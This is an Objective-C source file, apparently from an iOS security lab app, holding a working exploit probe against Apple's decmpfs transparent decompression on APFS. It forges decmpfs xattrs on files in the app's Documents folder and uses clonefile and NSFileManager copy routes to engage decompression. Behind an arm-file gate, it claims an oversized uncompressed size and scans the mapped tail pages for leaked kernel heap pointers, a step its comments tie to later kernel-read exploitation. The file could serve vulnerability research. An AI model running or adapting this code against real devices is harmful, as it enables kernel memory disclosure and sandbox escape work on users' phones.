//
//  P126BDecmpfsEngage.m — the decmpfs ENGAGE probe (note 296 §102).
//
//  RE VERDICT (out/rc/DECMPFS_ENGAGE_24C65.md): decmpfs is wired on APFS
//  in 24C65; the engage gate is NOT the xattr but the APFS inode
//  internal-flags bit 0x20 — set by the create/update path (orr #0x20 @
//  0xfffffe000aa035f0) and by the CLONE path (set_decmpfs_xattr_if_needed,
//  're-using existing decmpfs xattr for new ino'). The 113910 under-produce
//  guard is ABSENT (type-1 producer 0xfffffe000ae933e4 returns SUCCESS with
//  produced < requested; the caller clamps only vs file size).
//
//  THIS PROBE finds the userspace route that sets the flag from the app
//  sandbox, then arms the underflow:
//    R1 baseline: file + decmpfs xattr + mmap read (expected PLAIN — the
//        known result; confirms the xattr itself doesn't engage).
//    R2 clonefile: same file, clonefile() to a new name (same volume,
//        APFS clone path re-uses the xattr and should set bit 0x20), then
//        mmap read the CLONE.
//    R3 NSFileManager copy (copyItemAtPath — APFS uses the clone path
//        internally): same as R2 via the framework route.
//    R4 xattr-after-clone: clone a PLAIN file, THEN setxattr on the clone.
//    ENGAGE DETECTOR: we write a KNOWN byte pattern before the xattr;
//        if transparent decompression engages, the producer runs over our
//        pattern as 'chunks' and the mmap-read content DIVERGES from it
//        (or the cnode state changes the file size view) -> receipt.
//    R5 UNDERFLOW (ARM-GATED p126b_arm.txt): engaged file whose xattr
//        claims uncompressed_size >> file size -> mmap the claimed range
//        -> the producer under-produces -> the tail pages carry stale
//        kernel/UPL heap contents -> scan for kernel-band qwords =
//        THE 113910 KERNEL HEAP DISCLOSURE receipt.
//
//  Read-only against system state except our own Documents files. The
//  underflow arm is arm-gated (PANIC-POSSIBLE — stale page reads).
//  One tap per force-quit. hasKread stays NO (kread32 gate).
//

#import "P126BDecmpfsEngage.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <sys/mman.h>
#import <sys/xattr.h>
#import <sys/clonefile.h>
#import <unistd.h>
#import <string.h>

/* clonefile is declared in sys/attr.h on the iOS SDK — no extern needed */

#define P126B_BUILD   @"p126b-decmpfs-engage-v1"
#define P126B_MAGIC   0x66706d63   /* 'cmpf' */
#define P126B_FILE_SZ 0x8000
#define P126B_CLAIMED 0x8000       /* R1-R4: honest claim == real size */

static int g_fd = -1;
static void L(NSString *s) {
    const char *c = s.UTF8String;
    if (g_fd >= 0 && c) { write(g_fd, c, strlen(c)); write(g_fd, "\n", 1); fcntl(g_fd, F_FULLFSYNC); }
}
static int p126b_band(uint64_t q) {
    uint64_t hi = q >> 32;
    if (hi == 0xfffffe00) return 1;
    if (hi >= 0xffffffe0 && hi <= 0xffffffee) return 2;
    if ((q >> 36) == 0xfffffff) return 3;
    return 0;
}
/* craft: write the known pattern + set the decmpfs xattr (type 1 header) */
static BOOL p126b_craft(NSString *path, uint64_t claimed) {
    const char *p = path.fileSystemRepresentation;
    int fd = open(p, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) return NO;
    for (uint32_t blk = 0; blk < P126B_FILE_SZ / 0x100; blk++) {
        uint8_t b[0x100];
        for (int i = 0; i < 0x100; i++) b[i] = (uint8_t)(0xA0 ^ (blk & 0xff));
        b[0] = (uint8_t)(blk & 0xff); b[1] = 0xB1;   /* block id markers */
        if (write(fd, b, sizeof b) != sizeof b) { close(fd); return NO; }
    }
    close(fd);
    struct { uint32_t magic; uint32_t type; uint64_t usize; } hdr = {
        P126B_MAGIC, 1, claimed };
    if (setxattr(p, "com.apple.decmpfs", &hdr, sizeof hdr, 0, 0) != 0) return NO;
    /* also mirror the magic byte-order variant in a side xattr probe file
       is unnecessary — one header, both reads interpreted the same way
       for engage detection (content divergence), not correctness. */
    return YES;
}
/* mmap-read the file and classify: PLAIN (pattern intact) vs ENGAGED */
static NSString *p126b_read(NSString *path, int *nzDiv, int *bandOut, uint64_t *firstBandQ) {
    const char *p = path.fileSystemRepresentation;
    *nzDiv = 0; *bandOut = 0; *firstBandQ = 0;
    int fd = open(p, O_RDONLY);
    if (fd < 0) return @"open-failed";
    void *m = mmap(NULL, P126B_FILE_SZ, PROT_READ, MAP_SHARED, fd, 0);
    close(fd);
    if (m == MAP_FAILED) return @"mmap-failed";
    /* fault every page in (pagein path is where the engage hook lives) */
    volatile uint8_t *touch = (volatile uint8_t *)m;
    uint64_t sum = 0;
    for (size_t i = 0; i < P126B_FILE_SZ; i += 0x400) sum += touch[i];
    sum += touch[P126B_FILE_SZ - 1];
    (void)sum;
    /* classify */
    int div = 0;
    const uint8_t *b = (const uint8_t *)m;
    for (uint32_t blk = 0; blk < P126B_FILE_SZ / 0x100; blk++) {
        if (b[blk * 0x100] != (uint8_t)(blk & 0xff) ||
            b[blk * 0x100 + 1] != 0xB1) { div++; }
    }
    const uint64_t *qs = (const uint64_t *)m;
    for (size_t i = 0; i < P126B_FILE_SZ / 8; i++) {
        if (p126b_band(qs[i])) { if (!*bandOut) *firstBandQ = qs[i]; (*bandOut)++; }
    }
    *nzDiv = div;
    munmap(m, P126B_FILE_SZ);
    return div ? @"ENGAGED-DIVERGENT" : @"PLAIN";
}
/* the underflow read: claim a size far beyond the file, read the claimed range */
static void p126b_underflow(NSString *path, uint64_t claimed) {
    const char *p = path.fileSystemRepresentation;
    L([NSString stringWithFormat:@"  [R5] underflow arm: claiming 0x%llx bytes on a 0x%x file",
       (unsigned long long)claimed, P126B_FILE_SZ]);
    int fd = open(p, O_RDONLY);
    if (fd < 0) { L(@"  [R5] open failed"); return; }
    void *m = mmap(NULL, (size_t)claimed, PROT_READ, MAP_SHARED, fd, 0);
    close(fd);
    if (m == MAP_FAILED) {
        L(@"  [R5] mmap of claimed range failed (expected if the kernel clamps) — the honest negative shape");
        return;
    }
    volatile uint8_t *touch = (volatile uint8_t *)m;
    int band = 0; uint64_t firstQ = 0;
    for (uint64_t i = 0; i < claimed; i += 0x400) {
        uint8_t v = touch[i]; (void)v;          /* fault pages: pagein -> producer */
    }
    const uint64_t *qs = (const uint64_t *)m;
    for (uint64_t i = 0; i < claimed / 8; i++) {
        if (p126b_band(qs[i])) { if (!band) firstQ = qs[i]; band++; }
    }
    L([NSString stringWithFormat:@"  [R5] scan: kernel-band qwords=%d first=0x%016llx — "
                                @"band>0 = THE 113910 KERNEL HEAP DISCLOSURE receipt "
                                @"(under-produced pages carrying stale kernel contents). "
                                @"hasKread stays NO until the kread32 gate.",
       band, (unsigned long long)firstQ]);
    munmap(m, (size_t)claimed);
}

@implementation P126BDecmpfsEngage

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"" copy];
    int lfd = open([docs stringByAppendingPathComponent:@"p126b_decmpfs_log.txt"].fileSystemRepresentation,
                   O_CREAT | O_WRONLY | O_TRUNC, 0644);
    g_fd = lfd;
    void (^O)(NSString *) = ^(NSString *s) { [log appendString:s]; [log appendString:@"\n"]; L(s); };

    O([NSString stringWithFormat:@"=== p126b session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P126B_BUILD]);
    O([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    O(@"DECMPFS ENGAGE PROBE (RE: DECMPFS_ENGAGE_24C65.md): the gate is the APFS inode bit 0x20, "
      @"not the xattr. Routes: R1 xattr-only baseline (expected PLAIN); R2 clonefile; R3 "
      @"NSFileManager copy (clone internally); R4 xattr-after-clone; R5 ARM-GATED underflow "
      "(claimed size >> file size -> stale-tail heap disclosure). PANIC-POSSIBLE on R5. "
      @"One tap per force-quit. hasKread stays NO.");

    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL arm = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p126b_arm.txt"]];
    O([NSString stringWithFormat:@"[arm] R5 (underflow) %@", arm ? @"ARMED" : @"off (p126b_arm.txt to arm)"]);

    NSString *fa = [docs stringByAppendingPathComponent:@"dcf_a.bin"];
    NSString *fb = [docs stringByAppendingPathComponent:@"dcf_b.bin"];
    NSString *fc = [docs stringByAppendingPathComponent:@"dcf_c.bin"];
    NSString *fdst = [docs stringByAppendingPathComponent:@"dcf_d.bin"];

    /* ---- R1: baseline xattr-only ---- */
    [fm removeItemAtPath:fa error:nil]; [fm removeItemAtPath:fb error:nil];
    [fm removeItemAtPath:fc error:nil]; [fm removeItemAtPath:fdst error:nil];
    if (!p126b_craft(fa, P126B_CLAIMED)) { O(@"[-] craft failed (setxattr denied?)"); if (lfd>=0) close(lfd); return log; }
    O(@"[R1] crafted dcf_a.bin (pattern + type-1 xattr, claimed==real)");
    int d1 = 0, b1 = 0; uint64_t q1 = 0;
    NSString *r1 = p126b_read(fa, &d1, &b1, &q1);
    O([NSString stringWithFormat:@"[R1] read: %@ (divergent blocks=%d kernel-band=%d)", r1, d1, b1]);

    /* ---- R2: clonefile ---- */
    int cr = clonefile(fa.fileSystemRepresentation, fb.fileSystemRepresentation, 0);
    O([NSString stringWithFormat:@"[R2] clonefile(a->b) -> %d (%@)", cr, cr == 0 ? @"cloned" :
        [NSString stringWithFormat:@"errno=%d", errno]]);
    if (cr == 0) {
        int d2 = 0, b2 = 0; uint64_t q2 = 0;
        NSString *r2 = p126b_read(fb, &d2, &b2, &q2);
        O([NSString stringWithFormat:@"[R2] read CLONE: %@ (divergent blocks=%d kernel-band=%d)", r2, d2, b2]);
        if ([r2 hasPrefix:@"ENGAGED"]) {
            O(@"=== ENGAGE RECEIPT via clonefile — the APFS clone path set inode bit 0x20 and the "
              @"transparent-decompression producer ran over our pattern. Route found. ===");
        }
    }

    /* ---- R3: NSFileManager copy (framework clone route) ---- */
    NSError *err = nil;
    if ([[NSFileManager defaultManager] copyItemAtPath:fa toPath:fc error:&err]) {
        int d3 = 0, b3 = 0; uint64_t q3 = 0;
        NSString *r3 = p126b_read(fc, &d3, &b3, &q3);
        O([NSString stringWithFormat:@"[R3] read NSFileManager-copy: %@ (divergent blocks=%d kernel-band=%d)", r3, d3, b3]);
        if ([r3 hasPrefix:@"ENGAGED"]) O(@"=== ENGAGE RECEIPT via NSFileManager copy ===");
    } else {
        O([NSString stringWithFormat:@"[R3] copy failed: %@", err.localizedDescription]);
    }

    /* ---- R4: xattr-after-clone (plain file cloned, then xattr set) ---- */
    if (cr == 0) {
        /* build a plain file, clone it, then setxattr on the clone */
        NSString *fp = [docs stringByAppendingPathComponent:@"dcf_p.bin"];
        [fm removeItemAtPath:fp error:nil];
        p126b_craft(fp, P126B_CLAIMED);
        /* strip the xattr to make it 'plain', then clone, then re-set */
        removexattr(fp.fileSystemRepresentation, "com.apple.decmpfs", 0);
        int cr4 = clonefile(fp.fileSystemRepresentation, fdst.fileSystemRepresentation, 0);
        if (cr4 == 0) {
            struct { uint32_t magic; uint32_t type; uint64_t usize; } hdr = { P126B_MAGIC, 1, P126B_CLAIMED };
            setxattr(fdst.fileSystemRepresentation, "com.apple.decmpfs", &hdr, sizeof hdr, 0, 0);
            int d4 = 0, b4 = 0; uint64_t q4 = 0;
            NSString *r4 = p126b_read(fdst, &d4, &b4, &q4);
            O([NSString stringWithFormat:@"[R4] read xattr-after-clone: %@ (divergent blocks=%d kernel-band=%d)", r4, d4, b4]);
            if ([r4 hasPrefix:@"ENGAGED"]) O(@"=== ENGAGE RECEIPT via xattr-after-clone ===");
        } else {
            O([NSString stringWithFormat:@"[R4] clone failed errno=%d", errno]);
        }
    }

    /* ---- R5: the ARM-GATED underflow ---- */
    if (arm) {
        /* claim 0x100000 on the 0x8000 file via the best-engaging route */
        NSString *best = fb;   /* default: the clonefile product */
        struct { uint32_t magic; uint32_t type; uint64_t usize; } hdr = { P126B_MAGIC, 1, 0x100000 };
        setxattr(best.fileSystemRepresentation, "com.apple.decmpfs", &hdr, sizeof hdr, 0, 0);
        p126b_underflow(best, 0x100000);
    }

    O(@"hasKread=NO (kread32 gate). Panic = receipt (.ips first).");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
